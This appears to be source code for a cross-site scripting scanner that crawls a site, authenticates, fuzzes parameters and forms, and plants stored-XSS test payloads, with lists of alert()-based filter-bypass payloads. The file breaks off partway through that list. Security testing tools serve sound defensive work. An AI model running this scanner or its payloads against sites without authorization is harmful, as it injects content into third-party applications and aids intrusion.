#!/usr/bin/env python3
"""
XSSLite Pro - Enhanced XSS Scanner with Stored XSS Detection
Advanced XSS detection with comprehensive crawling, fuzzing, and vulnerability classification
Including: Reflected, Stored, DOM-based, and Blind XSS detection
"""

import requests
import argparse
import sys
import time
import re
import json
import random
import hashlib
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from bs4 import BeautifulSoup as bs
from urllib.parse import urljoin, urlencode, urlparse, parse_qs, quote, unquote
import urllib3
from collections import defaultdict, deque
import threading

# Disable warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    MAGENTA = '\033[95m'
    RESET = '\033[0m'
    BOLD = '\033[1m'
    ORANGE = '\033[38;5;208m'

def print_banner():
    print(f"""
{Colors.CYAN}{Colors.BOLD}
╔══════════════════════════════════════════════════════════╗
║                       XSSLite                            ║
║                  Beginner XSS Scanner                    ║
╚══════════════════════════════════════════════════════════╝
{Colors.RESET}
{Colors.YELLOW}For authorized security testing only!{Colors.RESET}
""")

class XSSScanner:
    def __init__(self, verbose=False, threads=5, cookies=None, auth_url=None, auth_data=None):
        self.verbose = verbose
        self.threads = threads
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        })
        
        # Add cookies if provided
        if cookies:
            self.session.headers.update({'Cookie': cookies})
            # Also set cookies in the session
            for cookie in cookies.split(';'):
                if '=' in cookie:
                    name, value = cookie.strip().split('=', 1)
                    self.session.cookies.set(name, value)
            print(f"{Colors.CYAN}[*] Cookies loaded: {cookies}{Colors.RESET}")
        
        # Authentication
        self.auth_url = auth_url
        self.auth_data = auth_data
        self.is_authenticated = False
        
        self.visited_urls = set()
        self.vulnerabilities = []
        self.stored_payloads_tracker = {}  # Track submitted payloads for stored XSS
        self.lock = threading.Lock()
        
        # Authenticate if credentials provided
        if auth_url and auth_data:
            self.authenticate()
    
    def authenticate(self):
        """Authenticate with the target application"""
        if not self.auth_url or not self.auth_data:
            return
            
        try:
            print(f"{Colors.CYAN}[AUTH] Authenticating with {self.auth_url}{Colors.RESET}")
            
            # Parse auth data
            auth_params = {}
            for param in self.auth_data.split('&'):
                if '=' in param:
                    key, value = param.split('=', 1)
                    auth_params[key] = value
            
            response = self.session.post(self.auth_url, data=auth_params, timeout=10, verify=False, allow_redirects=True)
            
            # Check if authentication was successful
            if response.status_code == 200:
                # Look for indicators of successful login
                if any(indicator in response.text.lower() for indicator in ['logout', 'welcome', 'dashboard', 'admin', 'success']):
                    self.is_authenticated = True
                    print(f"{Colors.GREEN}[+] Authentication successful{Colors.RESET}")
                    
                    # Store cookies for subsequent requests
                    if response.cookies:
                        cookie_str = '; '.join([f"{k}={v}" for k, v in response.cookies.get_dict().items()])
                        print(f"{Colors.CYAN}[*] Session cookies: {cookie_str}{Colors.RESET}")
                else:
                    print(f"{Colors.YELLOW}[!] Authentication may have failed - checking for login page{Colors.RESET}")
                    if 'login' in response.text.lower() or 'password' in response.text.lower():
                        print(f"{Colors.RED}[!] Still on login page - authentication failed{Colors.RESET}")
                    else:
                        self.is_authenticated = True
                        print(f"{Colors.GREEN}[+] Authentication appears successful{Colors.RESET}")
            else:
                print(f"{Colors.RED}[!] Authentication failed with status code: {response.status_code}{Colors.RESET}")
                
        except Exception as e:
            print(f"{Colors.RED}[!] Authentication error: {e}{Colors.RESET}")
    
    def print_status(self, message, color=Colors.BLUE):
        if self.verbose:
            print(f"{color}[*] {message}{Colors.RESET}")
    
    def print_vuln(self, message):
        with self.lock:
            print(f"{Colors.RED}[VULNERABLE] {message}{Colors.RESET}")
            self.vulnerabilities.append(message)
    
    def print_info(self, message):
        print(f"{Colors.GREEN}[+] {message}{Colors.RESET}")
    
    def print_warning(self, message):
        print(f"{Colors.YELLOW}[!] {message}{Colors.RESET}")

    # ===== ENHANCED CRAWLER =====
    def crawl_website(self, start_url, max_pages=50, max_depth=3):
        """Advanced crawler that extracts all URLs, forms, and parameters"""
        print(f"\n{Colors.MAGENTA}[CRAWLER] Starting deep crawl: {start_url}{Colors.RESET}")
        
        domain = urlparse(start_url).netloc
        scheme = urlparse(start_url).scheme
        base_url = f"{scheme}://{domain}"
        
        queue = deque([(start_url, 0)])
        discovered = {
            'urls': set(),
            'forms': [],
            'parameters': defaultdict(set),
            'endpoints': set(),
            'stored_xss_candidates': []  # Pages that might display stored content
        }
        
        while queue and len(discovered['urls']) < max_pages:
            url, depth = queue.popleft()
            
            if depth > max_depth:
                continue
            
            if url in self.visited_urls:
                continue
            
            self.visited_urls.add(url)
            discovered['urls'].add(url)
            
            try:
                response = self.session.get(url, timeout=10, verify=False)
                soup = bs(response.text, "html.parser")
                
                # Extract all links
                for link in soup.find_all("a", href=True):
                    href = link["href"]
                    full_url = urljoin(url, href)
                    
                    # Normalize URL
                    parsed = urlparse(full_url)
                    if parsed.netloc == domain:
                        # Remove fragments
                        clean_url = parsed._replace(fragment='').geturl()
                        
                        if clean_url not in discovered['urls'] and clean_url not in [u for u, _ in queue]:
                            queue.append((clean_url, depth + 1))
                        
                        # Extract parameters from URLs
                        if parsed.query:
                            discovered['endpoints'].add(clean_url)
                            params = parse_qs(parsed.query)
                            for param in params.keys():
                                discovered['parameters'][clean_url].add(param)
                
                # Extract all forms - identify stored XSS candidates
                for form in soup.find_all("form"):
                    form_data = self.extract_form_details(form, url)
                    discovered['forms'].append(form_data)
                    
                    # Check if this form is a stored XSS candidate
                    if self.is_stored_xss_form(form_data, soup):
                        discovered['stored_xss_candidates'].append(form_data)
                        self.print_status(f"Found stored XSS candidate form: {form_data['action']}", Colors.MAGENTA)
                
                # Check if this page displays stored content
                if self.is_stored_content_page(soup):
                    discovered['stored_xss_candidates'].append({'url': url, 'type': 'display_page'})
                
                # Extract JavaScript endpoints
                for script in soup.find_all("script", src=True):
                    src = script["src"]
                    if src and not src.startswith(('http://', 'https://')):
                        full_src = urljoin(url, src)
                        discovered['endpoints'].add(full_src)
                
                # Extract AJAX endpoints from inline JavaScript
                script_texts = soup.find_all("script", string=True)
                for script in script_texts:
                    endpoints = self.extract_js_endpoints(script.string, url)
                    discovered['endpoints'].update(endpoints)
                
                self.print_status(f"Crawled: {url} (Depth: {depth})")
                
            except Exception as e:
                if self.verbose:
                    self.print_warning(f"Error crawling {url}: {e}")
        
        self.print_info(f"Crawling complete: {len(discovered['urls'])} URLs, {len(discovered['forms'])} forms, {len(discovered['stored_xss_candidates'])} stored XSS candidates")
        return discovered
    
    def is_stored_xss_form(self, form_data, soup):
        """Check if a form is likely to be a stored XSS target"""
        # Check form action and inputs for stored XSS indicators
        action_lower = form_data['action'].lower()
        
        # Check for stored XSS URL patterns
        stored_patterns = [
            'guestbook', 'comment', 'post', 'add', 'create', 'submit',
            'message', 'feedback', 'review', 'xss', 'stored'
        ]
        
        for pattern in stored_patterns:
            if pattern in action_lower:
                return True
        
        # Check input field names
        for inp in form_data['inputs']:
            name = (inp.get('name') or '').lower()
            if any(pattern in name for pattern in ['comment', 'message', 'post', 'content', 'text', 'msg']):
                return True
        
        # Check for textarea (common in stored XSS forms)
        if any(inp.get('tag') == 'textarea' for inp in form_data['inputs']):
            return True
        
        return False
    
    def is_stored_content_page(self, soup):
        """Check if a page displays stored content"""
        # Look for elements that typically display stored content
        stored_indicators = [
            soup.find_all('div', class_=re.compile(r'(comment|message|post|guestbook)', re.I)),
            soup.find_all('table', class_=re.compile(r'(comment|message|guestbook)', re.I)),
            soup.find_all(id=re.compile(r'(comments|messages|posts)', re.I)),
        ]
        
        return any(len(indicator) > 0 for indicator in stored_indicators)
    
    def extract_form_details(self, form, base_url):
        """Extract detailed form information"""
        action = form.get("action", "")
        method = form.get("method", "get").lower()
        enctype = form.get("enctype", "application/x-www-form-urlencoded")
        
        # If no action, use the base_url (current page)
        if not action:
            target_url = base_url
        else:
            target_url = urljoin(base_url, action)
        
        inputs = []
        for input_tag in form.find_all(["input", "textarea", "select"]):
            input_data = {
                'type': input_tag.get("type", "text"),
                'name': input_tag.get("name"),
                'value': input_tag.get("value", ""),
                'tag': input_tag.name
            }
            if input_data['name']:
                inputs.append(input_data)
        
        return {
            'action': target_url,
            'method': method,
            'enctype': enctype,
            'inputs': inputs,
            'source_url': base_url
        }
    
    def extract_js_endpoints(self, js_code, base_url):
        """Extract API endpoints from JavaScript code"""
        endpoints = set()
        
        if not js_code:
            return endpoints
        
        # Look for common AJAX patterns
        patterns = [
            r'fetch\(["\']([^"\']+)["\']\)',
            r'\.ajax\([^)]*url:\s*["\']([^"\']+)["\']',
            r'\.get\(["\']([^"\']+)["\']',
            r'\.post\(["\']([^"\']+)["\']',
            r'XMLHttpRequest\([^)]*["\']([^"\']+)["\']',
            r'axios\.(?:get|post|put|delete)\(["\']([^"\']+)["\']'
        ]
        
        for pattern in patterns:
            matches = re.findall(pattern, js_code, re.IGNORECASE)
            for match in matches:
                if match and not match.startswith(('http://', 'https://')):
                    full_url = urljoin(base_url, match)
                    endpoints.add(full_url)
        
        return endpoints

    # ===== STORED XSS DETECTION =====
    def hash_payload(self, payload):
        """Generate a unique hash for tracking payloads"""
        return hashlib.md5(payload.encode()).hexdigest()[:8]
    
    def generate_unique_marker(self):
        """Generate a unique marker for tracking stored XSS"""
        return f"XSS{uuid.uuid4().hex[:8].upper()}"
    
    def check_for_stored_xss(self, url_to_check, marker, original_payload):
        """Check if a stored XSS payload appears on a page"""
        try:
            response = self.session.get(url_to_check, timeout=10, verify=False)
            response_text = response.text
            
            # Check for the marker in the response
            if marker in response_text:
                return True
            
            # Check for the payload (decoded/encoded variants)
            if original_payload in response_text:
                return True
            
            # Check for HTML-encoded version
            html_encoded = original_payload.replace('<', '&lt;').replace('>', '&gt;')
            if html_encoded in response_text:
                return True
            
            # Check URL-encoded version
            url_encoded = quote(original_payload)
            if url_encoded in response_text:
                return True
            
            return False
            
        except Exception as e:
            if self.verbose:
                self.print_warning(f"Error checking stored XSS at {url_to_check}: {e}")
            return False

    # ===== ADVANCED FUZZING ENGINE =====
    def fuzz_parameters(self, url, payloads, param_types=None):
        """Advanced parameter fuzzing with context awareness"""
        print(f"\n{Colors.MAGENTA}[FUZZER] Advanced fuzzing: {url}{Colors.RESET}")
        
        if "?" not in url:
            return []
        
        base, query = url.split("?", 1)
        params = parse_qs(query)
        
        results = []
        
        for param_name, param_values in params.items():
            self.print_status(f"Fuzzing parameter: {param_name}")
            
            # Determine parameter context
            context = self.detect_param_context(param_name, param_values[0])
            
            # Select appropriate payloads
            context_payloads = self.get_context_payloads(payloads, context)
            
            # Test each payload
            for payload in context_payloads[:20]:  # Limit for speed
                # Test different encoding techniques
                encoded_payloads = [
                    payload,  # Raw
                    quote(payload),  # URL encoded
                    quote(quote(payload)),  # Double URL encoded
                    payload.replace("<", "%3C").replace(">", "%3E"),  # HTML encoded in URL
                ]
                
                for encoded_payload in encoded_payloads:
                    test_params = params.copy()
                    test_params[param_name] = [encoded_payload]
                    
                    test_url = f"{base}?{urlencode(test_params, doseq=True)}"
                    
                    try:
                        response = self.session.get(test_url, timeout=5, verify=False)
                        
                        # Debug: print what we're testing
                        self.print_status(f"Testing {param_name}={payload[:30]}...")
                        
                        # Advanced detection techniques
                        vuln_type = self.detect_xss_vulnerability(
                            response, 
                            payload, 
                            encoded_payload,
                            param_name
                        )
                        
                        if vuln_type:
                            result = {
                                'url': test_url,
                                'parameter': param_name,
                                'payload': payload,
                                'type': vuln_type,
                                'context': context,
                                'encoded_as': encoded_payload
                            }
                            results.append(result)
                            self.print_vuln(f"{vuln_type} in {param_name}: {payload[:50]}...")
                            break  # Stop testing this parameter after first success
                    
                    except Exception as e:
                        if self.verbose:
                            self.print_warning(f"Error fuzzing {param_name}: {e}")
        
        return results
    
    def detect_param_context(self, param_name, param_value):
        """Detect the context of a parameter"""
        context = "unknown"
        
        # Check parameter name patterns
        param_lower = param_name.lower()
        if any(keyword in param_lower for keyword in ['search', 'query', 'q', 'keyword']):
            context = "search"
        elif any(keyword in param_lower for keyword in ['name', 'user', 'author']):
            context = "name"
        elif any(keyword in param_lower for keyword in ['email', 'mail']):
            context = "email"
        elif any(keyword in param_lower for keyword in ['url', 'link', 'website']):
            context = "url"
        elif any(keyword in param_lower for keyword in ['id', 'num', 'page']):
            context = "numeric"
        elif any(keyword in param_lower for keyword in ['comment', 'message', 'content']):
            context = "text"
        
        # Check value patterns
        if re.match(r'^\d+$', str(param_value)):
            context = "numeric"
        elif '@' in str(param_value):
            context = "email"
        
        return context
    
    def get_context_payloads(self, payloads, context):
        """Get payloads appropriate for the context"""
        context_payloads = []
        
        for payload in payloads:
            # Filter payloads based on context
            if context == "search":
                # Search contexts often allow more flexibility
                context_payloads.append(payload)
            elif context == "email":
                # Email contexts might have stricter validation
                if '@' in payload or payload.startswith(('javascript:', 'data:')):
                    context_payloads.append(payload)
            elif context == "url":
                # URL contexts
                if payload.startswith(('javascript:', 'data:', 'http://', 'https://')):
                    context_payloads.append(payload)
            elif context == "numeric":
                # Try to bypass numeric validation
                if any(char.isdigit() for char in payload):
                    context_payloads.append(payload)
            else:
                # Default: include all payloads
                context_payloads.append(payload)
        
        return context_payloads[:50]  # Limit payloads per context

    # ===== ENHANCED FORM TESTING WITH STORED XSS =====
    def test_forms(self, forms, payloads, discovered_urls=None, stored_candidates=None):
        """Test forms with advanced techniques including stored XSS"""
        print(f"\n{Colors.MAGENTA}[FORM TESTER] Testing {len(forms)} forms{Colors.RESET}")
        
        results = []
        
        # Separate stored XSS candidates from regular forms
        # Only include items that have 'action' (actual forms), not display pages
        stored_forms = [f for f in (stored_candidates or []) if 'action' in f]
        regular_forms = [f for f in forms if f not in stored_forms]
        
        # Test stored XSS forms first with special handling
        if stored_forms:
            print(f"{Colors.CYAN}[*] Testing {len(stored_forms)} stored XSS candidate forms{Colors.RESET}")
            for form in stored_forms:
                stored_results = self.test_stored_xss_form(form, payloads, discovered_urls)
                results.extend(stored_results)
        
        # Test regular forms for reflected XSS
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            for form in regular_forms:
                future = executor.submit(self.test_single_form_reflected, form, payloads)
                futures.append(future)
            
            for future in as_completed(futures):
                try:
                    form_results = future.result()
                    results.extend(form_results)
                except Exception as e:
                    if self.verbose:
                        self.print_warning(f"Error testing form: {e}")
        
        return results
    
    def test_stored_xss_form(self, form, payloads, discovered_urls):
        """Test a form specifically for stored XSS vulnerabilities"""
        results = []
        
        self.print_status(f"Testing stored XSS form: {form['action']}", Colors.MAGENTA)
        
        # Get stored XSS specific payloads
        stored_payloads = self.get_stored_xss_payloads()
        
        for input_field in form['inputs']:
            if input_field['type'] in ['hidden', 'submit', 'button', 'file']:
                continue
            
            field_name = input_field['name']
            self.print_status(f"Testing field for stored XSS: {field_name}")
            
            for payload_data in stored_payloads[:10]:  # Limit payloads
                marker = self.generate_unique_marker()
                
                # Create payload with unique marker
                if isinstance(payload_data, dict):
                    payload = payload_data['payload'].replace('MARKER', marker)
                    detection_method = payload_data.get('detection', 'marker')
                else:
                    payload = payload_data.replace('MARKER', marker)
                    detection_method = 'marker'
                
                # Prepare form data
                test_data = {}
                for inp in form['inputs']:
                    if inp['name']:
                        if inp['name'] == field_name:
                            test_data[inp['name']] = payload
                        else:
                            # Fill other fields with safe values
                            if inp['type'] == 'email':
                                test_data[inp['name']] = "test@test.com"
                            elif inp['type'] in ['text', 'search']:
                                test_data[inp['name']] = "test"
                            else:
                                test_data[inp['name']] = inp['value'] or "test"
                
                try:
                    # Submit the form
                    if form['method'] == 'post':
                        if form['enctype'] == 'multipart/form-data':
                            files = {k: (None, v) for k, v in test_data.items()}
                            response = self.session.post(form['action'], files=files, timeout=10, verify=False)
                        else:
                            response = self.session.post(form['action'], data=test_data, timeout=10, verify=False)
                    else:
                        test_url = f"{form['action']}?{urlencode(test_data)}"
                        response = self.session.get(test_url, timeout=10, verify=False)
                    
                    # Wait for storage
                    time.sleep(2)
                    
                    # Check if the form submission was successful
                    submission_success = response.status_code == 200 or 'success' in response.text.lower()
                    
                    # Now check for stored XSS in multiple locations
                    checked_urls = set()
                    stored_detected = False
                    
                    # 1. Check the form's action page
                    if self.check_for_stored_xss(form['action'], marker, payload):
                        result = {
                            'form_url': form['action'],
                            'field': field_name,
                            'payload': payload,
                            'type': 'Stored XSS',
                            'method': form['method'],
                            'verification_url': form['action'],
                            'marker': marker
                        }
                        results.append(result)
                        self.print_vuln(f"Stored XSS in form {form['action']} - Field: {field_name} | Payload: {payload[:60]}...")
                        stored_detected = True
                    
                    # 2. Check discovered URLs for stored content
                    if not stored_detected and discovered_urls:
                        # Prioritize URLs that might display stored content
                        priority_urls = []
                        other_urls = []
                        
                        for url in discovered_urls:
                            if any(pattern in url.lower() for pattern in ['guestbook', 'comment', 'view', 'post', 'message']):
                                priority_urls.append(url)
                            else:
                                other_urls.append(url)
                        
                        urls_to_check = priority_urls + other_urls
                        
                        for check_url in urls_to_check[:15]:  # Check up to 15 URLs
                            if check_url in checked_urls:
                                continue
                            checked_urls.add(check_url)
                            
                            if self.check_for_stored_xss(check_url, marker, payload):
                                result = {
                                    'form_url': form['action'],
                                    'field': field_name,
                                    'payload': payload,
                                    'type': 'Stored XSS',
                                    'method': form['method'],
                                    'verification_url': check_url,
                                    'marker': marker
                                }
                                results.append(result)
                                self.print_vuln(f"Stored XSS from form {form['action']} - Field: {field_name} | Payload: {payload[:60]}... (found at {check_url})")
                                stored_detected = True
                                break
                    
                    # 3. Check the source page (where the form was found)
                    if not stored_detected:
                        source_url = form.get('source_url')
                        if source_url and source_url not in checked_urls:
                            if self.check_for_stored_xss(source_url, marker, payload):
                                result = {
                                    'form_url': form['action'],
                                    'field': field_name,
                                    'payload': payload,
                                    'type': 'Stored XSS',
                                    'method': form['method'],
                                    'verification_url': source_url,
                                    'marker': marker
                                }
                                results.append(result)
                                self.print_vuln(f"Stored XSS from form {form['action']} - Field: {field_name} | Payload: {payload[:60]}... (found at source page)")
                                stored_detected = True
                    
                    # 4. Check common stored XSS display pages
                    if not stored_detected:
                        common_paths = [
                            '/guestbook.php', '/comments.php', '/messages.php',
                            '/view.php', '/posts.php', '/index.php'
                        ]
                        
                        base = urlparse(form['action'])
                        base_url = f"{base.scheme}://{base.netloc}"
                        
                        for path in common_paths:
                            check_url = base_url + path
                            if check_url not in checked_urls:
                                checked_urls.add(check_url)
                                if self.check_for_stored_xss(check_url, marker, payload):
                                    result = {
                                        'form_url': form['action'],
                                        'field': field_name,
                                        'payload': payload,
                                        'type': 'Stored XSS',
                                        'method': form['method'],
                                        'verification_url': check_url,
                                        'marker': marker
                                    }
                                    results.append(result)
                                    self.print_vuln(f"Stored XSS from form {form['action']} - Field: {field_name} | Payload: {payload[:60]}... (found at {check_url})")
                                    stored_detected = True
                                    break
                    
                    if stored_detected:
                        break  # Move to next field if stored XSS found
                
                except Exception as e:
                    if self.verbose:
                        self.print_warning(f"Error testing stored XSS field {field_name}: {e}")
        
        return results
    
    def test_single_form_reflected(self, form, payloads):
        """Test a single form for reflected XSS only"""
        results = []
        
        for input_field in form['inputs']:
            if input_field['type'] in ['hidden', 'submit', 'button']:
                continue
            
            field_name = input_field['name']
            
            for payload in payloads[:10]:  # Limit payloads
                test_data = {}
                for inp in form['inputs']:
                    if inp['name']:
                        if inp['name'] == field_name:
                            test_data[inp['name']] = payload
                        else:
                            test_data[inp['name']] = inp['value'] or "test"
                
                try:
                    if form['method'] == 'post':
                        response = self.session.post(form['action'], data=test_data, timeout=10, verify=False)
                    else:
                        test_url = f"{form['action']}?{urlencode(test_data)}"
                        response = self.session.get(test_url, timeout=10, verify=False)
                    
                    # Check for reflected XSS
                    if self.detect_reflected_xss(response.text, payload, payload):
                        result = {
                            'form_url': form['action'],
                            'field': field_name,
                            'payload': payload,
                            'type': 'Reflected XSS',
                            'method': form['method']
                        }
                        results.append(result)
                        self.print_vuln(f"Reflected XSS in form {form['action']} - Field: {field_name}")
                        break
                
                except Exception as e:
                    if self.verbose:
                        self.print_warning(f"Error testing form field {field_name}: {e}")
        
        return results

    # ===== ADVANCED VULNERABILITY DETECTION =====
    def detect_xss_vulnerability(self, response, original_payload, submitted_payload, param_name):
        """Advanced XSS vulnerability detection with classification"""
        
        response_text = response.text
        
        # Check for reflected XSS
        if self.detect_reflected_xss(response_text, original_payload, submitted_payload):
            return "Reflected XSS"
        
        # Check for DOM-based XSS indicators
        if self.detect_dom_xss_indicators(response_text, original_payload):
            return "DOM-based XSS (Potential)"
        
        # Check for stored XSS indicators (requires follow-up)
        if self.detect_stored_xss_indicators(response_text, original_payload):
            return "Stored XSS (Potential)"
        
        # Check for blind XSS indicators
        if self.detect_blind_xss_indicators(response_text):
            return "Blind XSS (Potential)"
        
        return None
    
    def detect_reflected_xss(self, response_text, original_payload, submitted_payload):
        """Detect reflected XSS vulnerabilities"""
        
        # Check if payload appears in response
        if original_payload in response_text:
            return True
        
        # Check for URL-decoded version
        if '%' in submitted_payload:
            try:
                decoded = unquote(submitted_payload)
                if decoded in response_text:
                    return True
                # Also check double decoded
                double_decoded = unquote(decoded)
                if double_decoded in response_text:
                    return True
            except:
                pass
        
        # Check for HTML-encoded version
        html_encoded = submitted_payload.replace('<', '&lt;').replace('>', '&gt;')
        if html_encoded in response_text and original_payload != html_encoded:
            return True
        
        # Check for double HTML encoding
        double_html = html_encoded.replace('<', '&lt;').replace('>', '&gt;')
        if double_html in response_text:
            return True
        
        # Check for partial reflection - look for key XSS indicators
        xss_indicators = ['alert', 'script', 'onerror', 'onload', 'javascript:', 'eval', 'onfocus']
        for indicator in xss_indicators:
            if indicator in original_payload.lower() and indicator in response_text.lower():
                # Check if it's in a script tag context
                if '<script' in original_payload.lower() and '<script' in response_text.lower():
                    return True
                if 'alert' in original_payload.lower() and 'alert' in response_text.lower():
                    return True
                if 'javascript:' in original_payload.lower() and 'javascript:' in response_text.lower():
                    return True
                if 'onerror=' in original_payload.lower() and 'onerror=' in response_text.lower():
                    return True
                if 'onload=' in original_payload.lower() and 'onload=' in response_text.lower():
                    return True
        
        # Check for partial reflection of key words
        words = original_payload.split()
        if len(words) > 1:
            reflected_words = sum(1 for word in words if word in response_text)
            if reflected_words / len(words) > 0.7:  # 70% of words reflected
                return True
        
        return False
    
    def detect_dom_xss_indicators(self, response_text, payload):
        """Detect potential DOM-based XSS indicators"""
        
        if not payload:
            return False
        
        # Look for JavaScript that uses user input
        dom_patterns = [
            r'document\.(?:write|writeln)\s*\([^)]*' + re.escape(payload[:20]),
            r'innerHTML\s*=\s*[^;]*' + re.escape(payload[:20]),
            r'outerHTML\s*=\s*[^;]*' + re.escape(payload[:20]),
            r'eval\s*\([^)]*' + re.escape(payload[:20]),
            r'setTimeout\s*\([^)]*' + re.escape(payload[:20]),
            r'setInterval\s*\([^)]*' + re.escape(payload[:20]),
        ]
        
        for pattern in dom_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                return True
        
        return False
    
    def detect_stored_xss_indicators(self, response_text, payload):
        """Detect potential stored XSS indicators"""
        # This would require follow-up requests to check persistence
        # For now, check if payload appears in areas where stored XSS might occur
        stored_patterns = [
            r'<div[^>]*class="[^"]*(?:comment|message|post|content)[^"]*"[^>]*>',
            r'<span[^>]*id="[^"]*(?:comment|message)[^"]*"[^>]*>',
            r'<td[^>]*class="[^"]*data[^"]*"[^>]*>',
        ]
        
        for pattern in stored_patterns:
            match = re.search(pattern, response_text, re.IGNORECASE)
            if match and payload in response_text[match.start():match.start()+500]:
                return True
        
        return False
    
    def detect_blind_xss_indicators(self, response_text):
        """Detect potential blind XSS indicators"""
        # Check for common blind XSS sinks
        blind_patterns = [
            r'<img[^>]*src="[^"]*',
            r'<iframe[^>]*src="[^"]*',
            r'<script[^>]*src="[^"]*',
            r'background-image:\s*url\([^)]*',
            r'fetch\([^)]*',
            r'XMLHttpRequest\([^)]*',
        ]
        
        for pattern in blind_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                return True
        
        return False

    # ===== PAYLOAD MANAGEMENT =====
    def load_payloads(self, wordlist_file=None):
        """Load and categorize payloads from wordlist"""
        if wordlist_file:
            try:
                with open(wordlist_file, 'r', encoding='utf-8', errors='ignore') as f:
                    payloads = [line.strip() for line in f if line.strip() and not line.startswith('#')]
                self.print_info(f"Loaded {len(payloads)} payloads from {wordlist_file}")
            except Exception as e:
                self.print_warning(f"Error loading wordlist: {e}. Using default payloads.")
                payloads = self.get_default_payloads()
        else:
            payloads = self.get_default_payloads()
            self.print_info(f"Using {len(payloads)} default payloads")
        
        # Categorize payloads
        categorized = self.categorize_payloads(payloads)
        return categorized
    
    def categorize_payloads(self, payloads):
        """Categorize payloads by type"""
        categories = {
            'basic': [],
            'advanced': [],
            'polyglot': [],
            'blind': [],
            'waf_bypass': []
        }
        
        for payload in payloads:
            payload_lower = payload.lower()
            
            # Categorize based on content
            if any(tag in payload_lower for tag in ['<script>', 'alert(', 'onerror=', 'onload=']):
                if 'polyglot' in payload_lower or len(payload) > 100:
                    categories['polyglot'].append(payload)
                else:
                    categories['basic'].append(payload)
            elif any(tech in payload_lower for tech in ['javascript:', 'data:', 'vbscript:']):
                categories['advanced'].append(payload)
            elif any(indicator in payload_lower for indicator in ['http://', 'https://', '.js']):
                categories['blind'].append(payload)
            elif any(bypass in payload_lower for bypass in ['%00', '\\x00', '/*', '*/', '<<', '>>']):
                categories['waf_bypass'].append(payload)
            else:
                categories['basic'].append(payload)
        
        # Combine all payloads
        all_payloads = []
        for category in categories.values():
            all_payloads.extend(category)
        
        return all_payloads[:500]  # Limit total payloads
    
    def get_stored_xss_payloads(self):
        """Get payloads specifically designed for stored XSS testing"""
        return [
            # Basic stored XSS with marker (Low security)
            {'payload': "<script>alert('MARKER')</script>", 'detection': 'marker'},
            {'payload': "<img src=x onerror=alert('MARKER')>", 'detection': 'marker'},
            {'payload': "<svg onload=alert('MARKER')>", 'detection': 'marker'},
            
            # Stored XSS with unique marker in comment
            {'payload': "<!--MARKER--><script>alert(1)</script>", 'detection': 'marker'},
            
            # Event-based stored XSS
            {'payload': "MARKER<img src=x onerror=alert('XSS')>", 'detection': 'marker'},
            {'payload': "MARKER<body onload=alert('XSS')>", 'detection': 'marker'},
            
            # HTML5 stored XSS
            {'payload': "MARKER<details open ontoggle=alert('XSS')>", 'detection': 'marker'},
            {'payload': "MARKER<video><source onerror=alert('XSS')>", 'detection': 'marker'},
            
            # Template-based stored XSS
            {'payload': "MARKER{{constructor.constructor('alert(1)')()}}", 'detection': 'marker'},
            
            # DOM-based stored XSS
            {'payload': "MARKER'-alert(1)-'", 'detection': 'marker'},
            {'payload': 'MARKER"-alert(1)-"', 'detection': 'marker'},
            
            # Inline stored XSS
            {'payload': "MARKER<script>alert(String.fromCharCode(88,83,83))</script>", 'detection': 'marker'},
            
            # Simple text that should be reflected back
            "MARKER-TEST-XSS-STORAGE",
            "MARKER_UNIQUE_IDENTIFIER",
            
            # ===== Medium Security Bypass Payloads =====
            {'payload': "MARKER<img src=x onerror=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg/onload=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<body onload=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<input onfocus=alert(1) autofocus>", 'detection': 'marker'},
            {'payload': "MARKER<select onfocus=alert(1) autofocus>", 'detection': 'marker'},
            {'payload': "MARKER<marquee onstart=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<video onerror=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<audio onerror=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<object data=javascript:alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<embed src=javascript:alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<iframe srcdoc=<script>alert(1)</script>>", 'detection': 'marker'},
            {'payload': "MARKER<details open ontoggle=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg><a xmlns:xlink=http://www.w3.org/1999/xlink xlink:href=javascript:alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg><animate onbegin=alert(1) attributeName=x>", 'detection': 'marker'},
            {'payload': "MARKER<svg><set attributeName=onmouseover to=alert(1)>", 'detection': 'marker'},
            
            # ===== High Security Bypass Payloads =====
            {'payload': "MARKER<img src=x onerror=alert(1) src=x>", 'detection': 'marker'},
            {'payload': "MARKER<img src=\"x\" onerror=\"alert(1)\">", 'detection': 'marker'},
            {'payload': "MARKER<img src=x onmouseover=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg><script>alert/*comment*/(1)</script></svg>", 'detection': 'marker'},
            {'payload': "MARKER<svg><script>alert(String.fromCharCode(88,83,83))</script></svg>", 'detection': 'marker'},
            {'payload': "MARKER<body onload=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<input onblur=alert(1) autofocus><input autofocus>", 'detection': 'marker'},
            {'payload': "MARKER<button onfocus=alert(1) autofocus>", 'detection': 'marker'},
            {'payload': "MARKER<keygen autofocus onfocus=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<video><track default onload=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg><animate attributeName=\"onclick\" to=\"alert(1)\">", 'detection': 'marker'},
            {'payload': "MARKER<svg><set attributeName=\"onmouseover\" to=\"alert(1)\">", 'detection': 'marker'},
